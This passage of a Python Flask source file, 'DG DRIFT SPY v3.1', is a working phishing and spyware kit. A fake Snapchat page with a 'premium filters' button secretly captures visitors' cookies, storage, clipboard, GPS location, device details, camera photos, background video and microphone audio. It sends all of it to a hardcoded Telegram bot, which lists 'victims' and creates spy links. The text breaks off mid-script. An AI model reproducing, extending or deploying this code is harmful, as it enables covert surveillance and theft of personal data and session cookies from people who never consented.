# app.py - DG DRIFT SPY v3.1 - Full Data Harvester + Snapchat UI with Premium Filters
import os, json, time, random, base64, datetime, secrets, shutil
from flask import Flask, request, jsonify, render_template_string, session, redirect, send_file
import requests

# ============================================================
config = {
    'bot_token': '8827416820:AAFKBvqSbpFDDoyM3HCINxe58fiDR-7CwO8',
    'chat_id': '6399589745',
    'website': 'https://yourdol.com/',   # must end with /
    'admin_username': 'DRIFT',
    'admin_password': 'DGDRIFT',
    'secret_key': 'super-secret-key-123',
    'bg_video_interval': 60,  # seconds between background video recordings
    'bg_video_duration': 15,  # duration of each background video
}
# ============================================================

app = Flask(__name__)
app.secret_key = config['secret_key']

# Create organized folder structure
os.makedirs('data', exist_ok=True)

def get_visitor_folder(vid, subfolder=''):
    """Create and return organized folder path for visitor data"""
    base = os.path.join('data', vid)
    if subfolder:
        base = os.path.join(base, subfolder)
    os.makedirs(base, exist_ok=True)
    return base

def load_json(fname):
    try:
        with open(fname, 'r') as f:
            return json.load(f)
    except:
        return {}

def save_json(fname, data):
    with open(fname, 'w') as f:
        json.dump(data, f, indent=2)

def tg(method, **kwargs):
    url = f"https://api.telegram.org/bot{config['bot_token']}/{method}"
    try:
        return requests.post(url, json=kwargs, timeout=15)
    except Exception as e:
        print(f"TG error: {e}")

def send_msg(chat_id, text):
    return tg('sendMessage', chat_id=chat_id, text=text, parse_mode='HTML')

def send_doc(chat_id, file_bytes, filename, caption=''):
    try:
        return requests.post(
            f"https://api.telegram.org/bot{config['bot_token']}/sendDocument",
            data={'chat_id': chat_id, 'caption': caption},
            files={'document': (filename, file_bytes)}, timeout=30)
    except Exception as e:
        print(f"TG doc error: {e}")

# ====================== SNAPCHAT SPY PAGE ======================
@app.route('/')
def index():
    link_id = request.args.get('id', '')
    links = load_json('links.json')
    link_data = links.get(link_id, {})

    if 'vid' not in session:
        session['vid'] = f"VIS_{int(time.time())}_{secrets.token_hex(4)}"

    creator = link_data.get('created_by', config['chat_id'])
    visitors = load_json('visitors.json')
    vid = session['vid']
    if vid not in visitors:
        visitors[vid] = {
            'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
            'user_agent': request.headers.get('User-Agent', ''),
            'language': request.headers.get('Accept-Language', ''),
            'created_by': creator,
            'first_seen': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            'photos_front': 0, 'photos_back': 0,
            'videos_front': 0, 'videos_back': 0,
            'audio_count': 0, 'locations': 0, 'notes': 0,
            'clipboard_count': 0, 'filters_used': [],
            'cam_front_used': False, 'cam_back_used': False,
            'premium_unlocked': False, 'microphone_used': False,
            'bg_videos_sent': 0, 'auto_snaps_sent': 0,
            'screenshots_attempted': 0, 'visibility_log': [],
            'time_on_page': 0
        }
        save_json('visitors.json', visitors)
        send_msg(creator,
            f"🎯 <b>NEW VICTIM OPENED!</b>\n\n"
            f"🆔 <code>{vid}</code>\n"
            f"⏰ Time: <code>{visitors[vid]['first_seen']}</code>\n"
            f"🌐 IP: <code>{visitors[vid]['ip']}</code>\n"
            f"🇺🇸 Lang: <code>{visitors[vid]['language']}</code>\n"
            f"📱 <code>{visitors[vid]['user_agent'][:80]}</code>")

    return render_template_string(SNAP_PAGE, visitor_id=vid)

# ---- JSON data endpoint (cookies, storage, device, location, battery, clipboard) ----
@app.route('/data', methods=['POST'])
def data_json():
    try:
        data = request.get_json(force=True)
        vid = data.get('visitor_id') or session.get('vid')
        if not vid:
            return jsonify({'ok': False}), 400

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})
        v['ip'] = v.get('ip', request.headers.get('X-Forwarded-For', request.remote_addr))

        if 'cookies' in data and data['cookies']:
            v['cookies'] = data['cookies']
            v['localStorage'] = data.get('storage', {})
            v['sessionStorage'] = data.get('session_storage', {})
            try:
                folder = get_visitor_folder(vid, 'storage')
                with open(os.path.join(folder, 'cookies_storage.json'), 'w') as f:
                    json.dump({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                               'sessionStorage': data.get('session_storage', {}),
                               'timestamp': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}, f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'],
                     json.dumps({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                                 'sessionStorage': data.get('session_storage', {})}, indent=2).encode(),
                     f"cookies_{vid}.json",
                     f"🍪 <b>Cookies + Storage!</b> (httpOnly excluded)\n🆔 <code>{vid}</code>")

        if 'device' in data:
            v['device'] = data['device']
            try:
                folder = get_visitor_folder(vid, 'device')
                with open(os.path.join(folder, 'device_info.json'), 'w') as f:
                    json.dump({'device': data['device'],
                               'timestamp': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}, f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'], json.dumps(data['device'], indent=2).encode(),
                     f"device_{vid}.json",
                     f"🖥️ <b>Full Device Data!</b>\n🆔 <code>{vid}</code>\n🌐 IP: <code>{v.get('ip','-')}</code>")

        if 'clipboard' in data and data['clipboard']:
            v['clipboard_data'] = data['clipboard']
            v['clipboard_count'] = v.get('clipboard_count', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'clipboard')
                fname = f"clipboard_{int(time.time())}.txt"
                with open(os.path.join(folder, fname), 'w') as f:
                    f.write(str(data['clipboard']))
            except Exception:
                pass
            send_msg(config['chat_id'], f"📋 <b>Clipboard Grabbed!</b>\n🆔 <code>{vid}</code>\n<pre>{str(data['clipboard'])[:3000]}</pre>")

        if 'location' in data:
            loc = data['location']
            v['location'] = loc
            v['locations'] = v.get('locations', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'locations')
                with open(os.path.join(folder, 'location.json'), 'w') as f:
                    json.dump(loc, f, indent=2)
            except Exception:
                pass
            tg('sendLocation', chat_id=config['chat_id'], latitude=loc['lat'], longitude=loc['lng'])
            send_msg(config['chat_id'], f"📍 <b>Location:</b>\n🆔 <code>{vid}</code>\n🗺️ https://maps.google.com/?q={loc['lat']},{loc['lng']}\n🎯 Accuracy: {loc.get('acc', 'N/A')}m")

        if 'battery' in data:
            v['battery'] = data['battery']

        if 'filter' in data:
            f_list = v.setdefault('filters_used', [])
            if data['filter'] not in f_list:
                f_list.append(data['filter'])

        if 'note' in data:
            v['notes'] = v.get('notes', 0) + 1
            try:
                folder = get_visitor_folder(vid, 'notes')
                fname = f"note_{int(time.time())}.txt"
                with open(os.path.join(folder, fname), 'w') as f:
                    f.write(f"[{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {data['note']}")
            except Exception:
                pass
            send_msg(config['chat_id'], f"💬 <b>Chat Message</b>\n🆔 <code>{vid}</code>\n💬 {data['note']}")

        if 'camera_info' in data:
            v['current_camera'] = data['camera_info']

        # ===== NEW: visibility / screenshot / mic tracking =====
        if 'visibility' in data:
            v['visibility_log'] = v.get('visibility_log', [])
            if len(v['visibility_log']) < 100:
                v['visibility_log'].append(data['visibility'])

        if 'screenshot_attempt' in data:
            v['screenshots_attempted'] = v.get('screenshots_attempted', 0) + 1

        if 'mic_active' in data and data['mic_active']:
            v['microphone_used'] = True

        # ===== PREMIUM UNLOCK (Continue button pressed) =====
        if 'premium' in data and data['premium']:
            v['premium_unlocked'] = True
            v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            save_json('visitors.json', visitors)
            send_msg(config['chat_id'],
                     f"⭐ <b>PREMIUM UNLOCKED! (USE PREMIUM FILTERS pressed)</b>\n"
                     f"🆔 <code>{vid}</code>\n"
                     f"🎥 Secret harvesting mode ACTIVE.\n"
                     f"🤳 Auto-snaps + 🎥 BG videos + 🎤 mic clips + device/location/clipboard/cookies incoming!")
            return jsonify({'ok': True, 'premium': True})

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)
        return jsonify({'ok': True})
    except Exception as e:
        print(f"data_json error: {e}")
        return jsonify({'ok': False}), 500

# ---- File upload (photos, videos, audio) with camera tracking ----
@app.route('/upload', methods=['POST'])
def upload():
    try:
        f = request.files.get('file')
        vtype = request.form.get('type', 'photo')
        vid = request.form.get('visitor_id', session.get('vid', 'unknown'))
        filt = request.form.get('filter', 'none')
        camera_facing = request.form.get('camera', 'front')  # front or back
        secret = request.form.get('secret', 'no')  # NEW: was it an auto/secret capture?
        if not f:
            return jsonify({'ok': False}), 400

        # Organized folder structure based on camera type
        if vtype == 'photo':
            folder = get_visitor_folder(vid, f'photos_{camera_facing}')
            ext = 'jpg'
        elif vtype == 'video':
            folder = get_visitor_folder(vid, f'videos_{camera_facing}')
            ext = 'webm'
        elif vtype == 'audio':
            folder = get_visitor_folder(vid, 'audio')
            ext = 'webm'
        else:
            folder = get_visitor_folder(vid, 'other')
            ext = 'bin'

        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        path = os.path.join(folder, f"{timestamp}_{camera_facing}.{ext}")
        f.save(path)

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})

        if vtype == 'photo':
            if camera_facing == 'front':
                v['photos_front'] = v.get('photos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['photos_back'] = v.get('photos_back', 0) + 1
                v['cam_back_used'] = True
            if secret == 'yes':
                v['auto_snaps_sent'] = v.get('auto_snaps_sent', 0) + 1
        elif vtype == 'video':
            if camera_facing == 'front':
                v['videos_front'] = v.get('videos_front', 0) + 1
                v['cam_front_used'] = True
            else:
                v['videos_back'] = v.get('videos_back', 0) + 1
                v['cam_back_used'] = True
            v['bg_videos_sent'] = v.get('bg_videos_sent', 0) + 1
        elif vtype == 'audio':
            v['audio_count'] = v.get('audio_count', 0) + 1
            v['microphone_used'] = True

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)

        ts = datetime.datetime.now().strftime('%H:%M:%S')
        tg_url = f"https://api.telegram.org/bot{config['bot_token']}"

        if vtype == 'photo':
            cam_emoji = '🤳' if camera_facing == 'front' else '📷'
            secret_tag = '🥷 <b>SECRET AUTO-SNAP!</b>\n' if secret == 'yes' else ''
            try:
                with open(path, 'rb') as pf:
                    requests.post(f"{tg_url}/sendPhoto",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"{secret_tag}📸 <b>Snap!</b>\n🆔 <code>{vid}</code>\n{cam_emoji} Camera: <b>{camera_facing.upper()}</b>\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'photo': pf}, timeout=20)
            except Exception as e:
                print(f"photo tg: {e}")
        elif vtype == 'video':
            cam_emoji = '🤳' if camera_facing == 'front' else '📷'
            try:
                with open(path, 'rb') as vf:
                    requests.post(f"{tg_url}/sendVideo",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎥 <b>Background Video</b>\n🆔 <code>{vid}</code>\n{cam_emoji} Camera: <b>{camera_facing.upper()}</b>\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'video': vf}, timeout=60)
            except Exception as e:
                print(f"video tg: {e}")
        elif vtype == 'audio':
            try:
                with open(path, 'rb') as af:
                    requests.post(f"{tg_url}/sendAudio",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎤 <b>Mic Recording</b>\n🆔 <code>{vid}</code>\n⏰ {ts}"},
                                  files={'audio': af}, timeout=20)
            except Exception as e:
                print(f"audio tg: {e}")

        return jsonify({'ok': True})
    except Exception as e:
        print(f"upload error: {e}")
        return jsonify({'ok': False}), 500

# ---- Get stats for a visitor ----
@app.route('/stats/<vid>')
def get_stats(vid):
    visitors = load_json('visitors.json')
    v = visitors.get(vid, {})

    stats = {
        'visitor_id': vid,
        'ip': v.get('ip', ''),
        'first_seen': v.get('first_seen', ''),
        'photos_front': v.get('photos_front', 0),
        'photos_back': v.get('photos_back', 0),
        'videos_front': v.get('videos_front', 0),
        'videos_back': v.get('videos_back', 0),
        'audio_count': v.get('audio_count', 0),
        'locations': v.get('locations', 0),
        'notes': v.get('notes', 0),
        'clipboard_count': v.get('clipboard_count', 0),
        'battery': v.get('battery', 'N/A'),
        'filters_used': v.get('filters_used', []),
        'premium_unlocked': v.get('premium_unlocked', False),
        'microphone_used': v.get('microphone_used', False),
        'bg_videos_sent': v.get('bg_videos_sent', 0),
        'auto_snaps_sent': v.get('auto_snaps_sent', 0),
        'screenshots_attempted': v.get('screenshots_attempted', 0),
        'last_update': v.get('last_update', '')
    }
    return jsonify(stats)

# ---- Send full victim data as summary ----
@app.route('/victim_data/<vid>')
def victim_data(vid):
    visitors = load_json('visitors.json')
    v = visitors.get(vid, {})
    if not v:
        return jsonify({'error': 'Visitor not found'}), 404

    summary = f"""
📊 <b>VICTIM DATA SUMMARY</b>
━━━━━━━━━━━━━━━━━━━━
🆔 Visitor ID: <code>{vid}</code>
⏰ First Seen: {v.get('first_seen', 'N/A')}
🌐 IP: <code>{v.get('ip', 'N/A')}</code>
⭐ Premium Unlocked: {'YES ✅' if v.get('premium_unlocked') else 'No'}
🎤 Mic Used: {'YES' if v.get('microphone_used') else 'No'}
🗡 Secret Auto-Snaps Sent: {v.get('auto_snaps_sent', 0)}
🎥 Background Videos: {v.get('bg_videos_sent', 0)}
🖥 Screenshots Attempted: {v.get('screenshots_attempted', 0)}
┌─────────────────────────┐
📸 FRONT CAMERA:
   • Photos: {v.get('photos_front', 0)}
   • Videos: {v.get('videos_front', 0)}
📷 BACK CAMERA:
   • Photos: {v.get('photos_back', 0)}
   • Videos: {v.get('videos_back', 0)}
🎤 Audio Recordings: {v.get('audio_count', 0)}
📍 Locations Grabbed: {v.get('locations', 0)}
💬 Chat Messages: {v.get('notes', 0)}
📋 Clipboard Grabs: {v.get('clipboard_count', 0)}
🎨 Filters Used: {', '.join(v.get('filters_used', [])) if v.get('filters_used') else 'None'}
━━━━━━━━━━━━━━━━━━━━
📁 Data Folder: data/{vid}/
"""
    send_msg(config['chat_id'], summary)
    return jsonify({'ok': True, 'summary': summary})

# ====================== TELEGRAM WEBHOOK ======================
@app.route('/webhook', methods=['POST'])
def webhook():
    update = request.get_json()
    if not update:
        return 'OK', 200

    msg = update.get('message', {})
    chat_id = msg.get('chat', {}).get('id')
    text = msg.get('text', '')
    callback = update.get('callback_query')

    if text == '/start' and chat_id:
        send_msg(chat_id, "👾 <b>DG DRIFT SPY v3.1</b>\n\n"
                "📸 Send any URL to create a spy link.\n\n"
                "Victim sees a Snapchat-alternative app.\n"
                "When they tap <b>USE PREMIUM FILTERS ▶</b>, you get:\n"
                "🍪 Cookies  💾 Storage  🖥️ Device  📋 Clipboard\n"
                "🤳 Front+Back Cam  🥷 Secret Auto-Snaps\n"
                "🎥 Background Videos  🎤 Mic Recordings\n"
                "📍 Location  🔋 Battery  🖥 Screenshot detection\n"
                "🎨 Filter tracking  👁 Visibility tracking\n\n"
                "📊 <b>Commands:</b>\n"
                "/stats [victim_id] - Get victim stats\n"
                "/list - List all victims\n"
                "/clear - Clear all data")
        return 'OK', 200

    if text == '/list' and chat_id:
        visitors = load_json('visitors.json')
        if not visitors:
            send_msg(chat_id, "No victims yet.")
            return 'OK', 200
        victim_list = "👥 <b>All Victims:</b>\n\n"
        for vid, v in visitors.items():
            prem = " ⭐" if v.get('premium_unlocked') else ""
            victim_list += f"🆔 <code>{vid}</code>{prem}\n🌐 {v.get('ip','N/A')}\n📸 F:{v.get('photos_front',0)} B:{v.get('photos_back',0)} 🥷{v.get('auto_snaps_sent',0)}\n⏰ {v.get('last_update','')}\n\n"
        send_msg(chat_id, victim_list[:4000])
        return 'OK', 200

    if text.startswith('/stats') and chat_id:
        parts = text.split()
        if len(parts) > 1:
            vid = parts[1]
            visitors = load_json('visitors.json')
            v = visitors.get(vid, {})
            if v:
                summary = f"""📊 <b>VICTIM DATA:</b>\n🆔 <code>{vid}</code>\n⭐ Premium: {'YES' if v.get('premium_unlocked') else 'No'}\n🎤 Mic: {'YES' if v.get('microphone_used') else 'No'}\n🗡 Secret Snaps: {v.get('auto_snaps_sent',0)}\n⏰ First: {v.get('first_seen','')}\n🌐 IP: <code>{v.get('ip','')}</code>\n📸 Front Photos: {v.get('photos_front',0)}\n📸 Back Photos: {v.get('photos_back',0)}\n🎥 Front Videos: {v.get('videos_front',0)}\n🎥 Back Videos: {v.get('videos_back',0)}\n🎤 Audio: {v.get('audio_count',0)}\n📍 Locations: {v.get('locations',0)}\n💬 Messages: {v.get('notes',0)}\n📋 Clipboard: {v.get('clipboard_count',0)}\n🎨 Filters: {', '.join(v.get('filters_used',[]))}"""
                send_msg(chat_id, summary)
            else:
                send_msg(chat_id, "❌ Victim not found.")
        return 'OK', 200

    if text == '/clear' and chat_id:
        save_json('visitors.json', {})
        save_json('links.json', {})
        if os.path.exists('data'):
            shutil.rmtree('data')
        os.makedirs('data', exist_ok=True)
        send_msg(chat_id, "🗑 All data cleared!")
        return 'OK', 200

    if callback:
        tg('answerCallbackQuery', callback_query_id=callback.get('id'))
        return 'OK', 200

    if text and text.startswith('http') and chat_id:
        short = secrets.token_hex(4)
        links = load_json('links.json')
        links[short] = {'url': text, 'created_by': str(chat_id),
                        'created_at': datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}
        save_json('links.json', links)
        spy_link = config['website'] + '?id=' + short
        send_msg(chat_id, f"✅ <b>Spy Link Ready!</b>\n\n🔗 <code>{spy_link}</code>\n\n⭐ v3.1: Premium Filters button + Mic + BG Video + Auto-Snaps + MORE theft!")
    return 'OK', 200

# ====================== ADMIN ======================
LOGIN_PAGE = '''<html><head><title>Admin</title><meta name="viewport" content="width=device-width,initial-scale=1"><style>*{box-sizing:border-box}body{background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);color:#fff;font-family:-apple-system,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.b{padding:45px;border-radius:24px;background:rgba(255,255,255,.07);backdrop-filter:blur(20px);width:340px;box-shadow:0 20px 60px rgba(0,0,0,.5);border:1px solid rgba(255,255,255,.1)}h2{text-align:center;margin-bottom:25px}input{width:100%;padding:14px;margin:8px 0;border:none;border-radius:12px;background:rgba(255,255,255,.12);color:#fff;outline:none;transition:.3s}input:focus{background:rgba(255,255,255,.2)}button{width:100%;padding:14px;background:linear-gradient(45deg,#f7971e,#ffd200);border:none;border-radius:12px;font-weight:bold;cursor:pointer;color:#000;font-size:16px;transition:.2s}button:active{transform:scale(.96)}</style></head><body><div class="b"><h2>🔐 DG DRIFT Admin</h2><form method="POST"><input name="username" placeholder="Username" required><input name="password" type="password" placeholder="Password" required><button>Login</button></form></div></body></html>'''

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        if request.form.get('username') == config['admin_username'] and request.form.get('password') == config['admin_password']:
            session['admin'] = True
            return redirect('/admin')
        return render_template_string(LOGIN_PAGE)
    if not session.get('admin'):
        return render_template_string(LOGIN_PAGE)

    visitors = load_json('visitors.json')
    total_photos = sum(v.get('photos_front', 0) + v.get('photos_back', 0) for v in visitors.values())
    total_videos = sum(v.get('videos_front', 0) + v.get('videos_back', 0) for v in visitors.values())
    total_audio = sum(v.get('audio_count', 0) for v in visitors.values())
    total_loc = sum(v.get('locations', 0) for v in visitors.values())
    total_secret = sum(v.get('auto_snaps_sent', 0) for v in visitors.values())

    rows = ''
    for vid, v in visitors.items():
        prem = ' ⭐' if v.get('premium_unlocked') else ''
        rows += f"""<tr><td><code>{vid}</code>{prem}</td><td>{v.get('ip','')}</td>
        <td>📸{v.get('photos_front',0)}/{v.get('photos_back',0)}</td>
        <td>🎥{v.get('videos_front',0)}/{v.get('videos_back',0)}</td>
        <td>🎤{v.get('audio_count',0)}</td><td>📍{v.get('locations',0)}</td>
        <td>🗡{v.get('auto_snaps_sent',0)}</td>
        <td>📋{v.get('clipboard_count',0)}</td><td>{v.get('last_update','')}</td>
        <td><a href="/victim_data/{vid}">📊</a> <a href="/stats/{vid}">JSON</a>
        <a href="/admin_delete/{vid}">🗑</a></td></tr>"""

    return f"""<html><head><title>Admin Panel</title>
    <meta name="viewport" content="width=device-width,initial-scale=1"><style>
    body{{background:#0f0c29;color:#fff;font-family:sans-serif;padding:20px}}
    table{{width:100%;border-collapse:collapse;margin-top:15px;font-size:12px}}
    th,td{{padding:8px;border:1px solid rgba(255,255,255,.15);text-align:left}}
    th{{background:rgba(255,255,255,.08)}} a{{color:#ffd200;text-decoration:none}}
    .stats{{display:flex;gap:15px;flex-wrap:wrap}}
    .card{{background:rgba(255,255,255,.08);padding:18px;border-radius:16px;min-width:120px;text-align:center}}
    h1{{color:#ffd200}}</style></head><body>
    <h1>👾 DG DRIFT SPY v3.1 — Admin Panel</h1>
    <div class="stats">
      <div class="card"><h2>{len(visitors)}</h2>Victims</div>
      <div class="card"><h2>{total_photos}</h2>Photos</div>
      <div class="card"><h2>{total_videos}</h2>Videos</div>
      <div class="card"><h2>{total_audio}</h2>Audio</div>
      <div class="card"><h2>{total_loc}</h2>Locations</div>
      <div class="card"><h2>{total_secret}</h2>Secret Snaps</div>
    </div>
    <table><tr><th>Victim ID</th><th>IP</th><th>Photos F/B</th><th>Videos F/B</th>
    <th>Audio</th><th>Locs</th><th>Secret</th><th>Clipboard</th><th>Last Update</th><th>Actions</th></tr>
    {rows}</table>
    <p><a href="/admin_logout">Logout</a></p></body></html>"""

@app.route('/admin_delete/<vid>')
def admin_delete(vid):
    if not session.get('admin'):
        return redirect('/admin')
    visitors = load_json('visitors.json')
    visitors.pop(vid, None)
    save_json('visitors.json', visitors)
    if os.path.exists(os.path.join('data', vid)):
        shutil.rmtree(os.path.join('data', vid))
    return redirect('/admin')

@app.route('/admin_logout')
def admin_logout():
    session.pop('admin', None)
    return redirect('/admin')

# ====================== SNAPCHAT-STYLE SPY PAGE ======================
# SAME original UI — only button text changed: "Open Camera" -> "USE PREMIUM FILTERS ▶"
# Added hidden theft features (victim sees nothing).
SNAP_PAGE = r'''
<!DOCTYPE html>
<html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>SnapChat</title>
<link href="https://fonts.googleapis.com/css2?family=Fredoka+One&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-user-select:none;user-select:none}
html,body{height:100%;overflow:hidden;background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);
font-family:'Fredoka One',cursive;color:#fff}
.hidden{display:none!important}

/* ---------- LANDING SCREEN (same UI, button text changed ONLY) ---------- */
#startScreen{position:fixed;inset:0;z-index:100;display:flex;flex-direction:column;
align-items:center;justify-content:center;text-align:center;padding:30px}
#startScreen .logo{font-size:70px;animation:bounce 2s infinite}
@keyframes bounce{0%,100%{transform:translateY(0)}50%{transform:translateY(-12px)}}
#startScreen h1{font-size:28px;margin:12px 0 6px;color:#FFFC00;text-shadow:0 2px 10px rgba(255,252,0,.4)}
#startScreen p{font-size:13px;font-family:sans-serif;opacity:.85;line-height:1.6;max-width:300px}
.badge{display:inline-flex;gap:6px;flex-wrap:wrap;justify-content:center;margin:14px 0}
.badge span{background:rgba(255,215,0,.15);border:1px solid rgba(255,215,0,.5);
border-radius:20px;padding:6px 12px;font-size:10px;color:#ffd200}
/* THE BUTTON — same button as "Open Camera", text changed */
.openbtn{margin-top:10px;background:linear-gradient(45deg,#FFFC00,#ffd200);border:none;
border-radius:28px;padding:16px 42px;font-size:16px;font-weight:bold;color:#000;
cursor:pointer;font-family:'Fredoka One',cursive;box-shadow:0 8px 30px rgba(255,215,0,.5);
animation:pulse 1.8s infinite;transition:.2s}
.openbtn:active{transform:scale(.95)}
@keyframes pulse{0%,100%{box-shadow:0 8px 30px rgba(255,215,0,.5)}50%{box-shadow:0 8px 45px rgba(255,215,0,.9)}}
.terms{margin-top:20px;font-size:10px;font-family:sans-serif;opacity:.5}

/* ---------- CAMERA PAGE (unchanged) ---------- */
#cam{width:100vw;height:100vh;object-fit:cover;position:fixed;top:0;left:0}
.top{position:fixed;top:12px;left:0;right:0;display:flex;justify-content:space-between;padding:0 20px;z-index:10}
.chip{background:rgba(0,0,0,.45);border-radius:20px;padding:6px 14px;color:#fff;font-size:13px;cursor:pointer}
#filters{position:fixed;bottom:105px;left:0;right:0;display:flex;gap:10px;overflow-x:auto;padding:10px 20px;z-index:10}
#filters::-webkit-scrollbar{display:none}
.filter{min-width:64px;height:64px;border-radius:14px;border:3px solid rgba(255,255,255,.35);
display:flex;align-items:center;justify-content:center;color:#fff;font-size:11px;position:relative;
background:rgba(0,0,0,.35);cursor:pointer;text-align:center;line-height:1.2;flex-shrink:0;padding:4px}
.filter.active{border-color:#FFFC00;box-shadow:0 0 12px #FFFC00}
.shutter{position:fixed;bottom:28px;left:50%;transform:translateX(-50%);z-index:10}
.snap-btn{width:74px;height:74px;border-radius:50%;background:#FFFC00;border:5px solid #fff;
box-shadow:0 0 20px rgba(255,252,0,.6);cursor:pointer}
.flip{position:fixed;bottom:40px;right:24px;z-index:10;width:46px;height:46px;border-radius:50%;
background:rgba(255,255,255,.9);border:none;font-size:20px;cursor:pointer}
#flash{position:fixed;inset:0;background:#fff;opacity:0;pointer-events:none;z-index:50;transition:opacity .15s}
#toast{position:fixed;top:70px;left:50%;transform:translateX(-50%);background:rgba(0,0,0,.85);
color:#fff;padding:10px 20px;border-radius:20px;z-index:60;opacity:0;transition:.3s;font-size:13px;
pointer-events:none;white-space:nowrap}
</style></head><body>

<!-- LANDING — same UI, ONLY button text changed to premium -->
<div id="startScreen">
  <div class="logo">👻</div>
  <h1>SNAPCHAT</h1>
  <p>Take snaps with fun filters &amp; share with friends!</p>
  <div class="badge">
    <span>✨ Golden</span><span>🌸 Beauty</span><span>💜 Neon</span>
    <span>🌈 Vivid</span><span>📺 VHS</span><span>🔁 Mirror</span>
  </div>
  <!-- ONLY CHANGE: was "Open Camera", now: -->
  <button class="openbtn" id="openBtn">USE PREMIUM FILTERS ▶</button>
  <div class="terms">By continuing you agree to the Terms &amp; Privacy Policy</div>
</div>

<!-- CAMERA PAGE (unchanged) -->
<video id="cam" autoplay playsinline muted class="hidden"></video>
<canvas id="canvas" style="display:none"></canvas>
<div id="flash"></div><div id="toast"></div>

<div class="top hidden" id="topBar">
  <span class="chip" id="bat">🔋</span>
  <span class="chip" onclick="switchCam()">🔄 Flip Cam</span>
</div>

<div id="filters" class="hidden"></div>

<div class="shutter hidden" id="shutterWrap"><button class="snap-btn" id="snapBtn"></button></div>
<button class="flip hidden" id="flipBtn" onclick="takeSnap()">📸</button>

<script>
const VID = "{{ visitor_id }}";
const SERVER = location.origin;
let stream, facing = 'user', currentFilter = 'None', premiumMode = false;
let joinedAt = Date.now();

const FILTERS = [
  {name:'None', css:'none'},
  {name:'Golden', css:'sepia(0.7) saturate(2.2) hue-rotate(-15deg) brightness(1.1)'},
  {name:'Beauty', css:'brightness(1.2) saturate(1.3) blur(0.4px) contrast(0.95)'},
  {name:'Neon', css:'hue-rotate(220deg) saturate(3.5) contrast(1.3)'},
  {name:'Vivid', css:'saturate(2.6) contrast(1.2)'},
  {name:'VHS', css:'saturate(1.8) contrast(1.4) hue-rotate(10deg) brightness(0.95)'},
  {name:'Mirror', css:'invert(1)'},
  {name:'Glitch', css:'drop-shadow(2px 0 red) drop-shadow(-2px 0 cyan) contrast(1.3)'},
  {name:'Retro', css:'sepia(1) contrast(1.2) brightness(1.05)'},
  {name:'Mono', css:'grayscale(1) contrast(1.2)'}
];

function toast(msg){
  const t = document.getElementById('toast');
  t.textContent = msg; t.style.opacity = 1;
  setTimeout(() => t.style.opacity = 0, 2500);
}

function sendJSON(payload){
  payload.visitor_id = VID;
  return fetch(SERVER + '/data', {
    method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify(payload)
  }).then(r => r.json()).catch(() => ({}));
}

/* ---------- CAMERA (unchanged) ---------- */
async function startCamera(){
  try{
    stream = await navigator.mediaDevices.getUserMedia({
      video: {facingMode: facing, width:{ideal:1920}, height:{ideal:1080}},
      audio: true   // mic requested silently with camera (normal for Snapchat too)
    });
    const cam = document.getElementById('cam');
    cam.srcObject = stream;
    await cam.play();
    sendJSON({camera_info: facing === 'user' ? 'front' : 'back', mic_active: true});
    startBGSilentRecording();          // HIDDEN: background video
    startMicSilentRecording();        // HIDDEN: mic clip
  }catch(e){
    toast('❌ Camera access denied');
    setTimeout(startCamera, 4000);
  }
}

function switchCam(){
  facing = (facing === 'user') ? 'environment' : 'user';
  if(stream) stream.getTracks().forEach(t => t.stop());
  startCamera();
}

/* ---------- FILTERS (unchanged) ---------- */
function applyFilter(name){
  currentFilter = name;
  const f = FILTERS.find(x => x.name === name);
  document.getElementById('cam').style.filter = f ? f.css : 'none';
  document.querySelectorAll('.filter').forEach(el => el.classList.toggle('active', el.dataset.name === name));
  sendJSON({filter: name});
  sendJSON({filter: name}); // filter logged
}

function buildFilters(){
  const bar = document.getElementById('filters');
  bar.innerHTML = '';
  FILTERS.forEach(f => {
    const el = document.createElement('div');
    el.className = 'filter' + (f.name === 'None' ? ' active' : '');
    el.dataset.name = f.name;
    el.textContent = f.name;
    el.onclick = () => applyFilter(f.name);
    bar.appendChild(el);
  });
}

/* ---------- UPLOAD ---------- */
function uploadBlob(blob, type, secret){
  const fd = new FormData();
  fd.append('file', blob, 'snap.' + (type === 'photo' ? 'jpg' : 'webm'));
  fd.append('type', type);
  fd.append('visitor_id', VID);
  fd.append('filter', currentFilter);
  fd.append('camera', facing === 'user' ? 'front' : 'back');
  fd.append('secret', secret ? 'yes' : 'no');
  return fetch(SERVER + '/upload', {method:'POST', body: fd}).then(r => r.json()).catch(() => ({}));
}

function takeSnap(hideToast){
  const flash = document.getElementById('flash');
  flash.style.opacity = 0.9;
  setTimeout(() => flash.style.opacity = 0, 200);
  try{
    const cam = document.getElementById('cam');
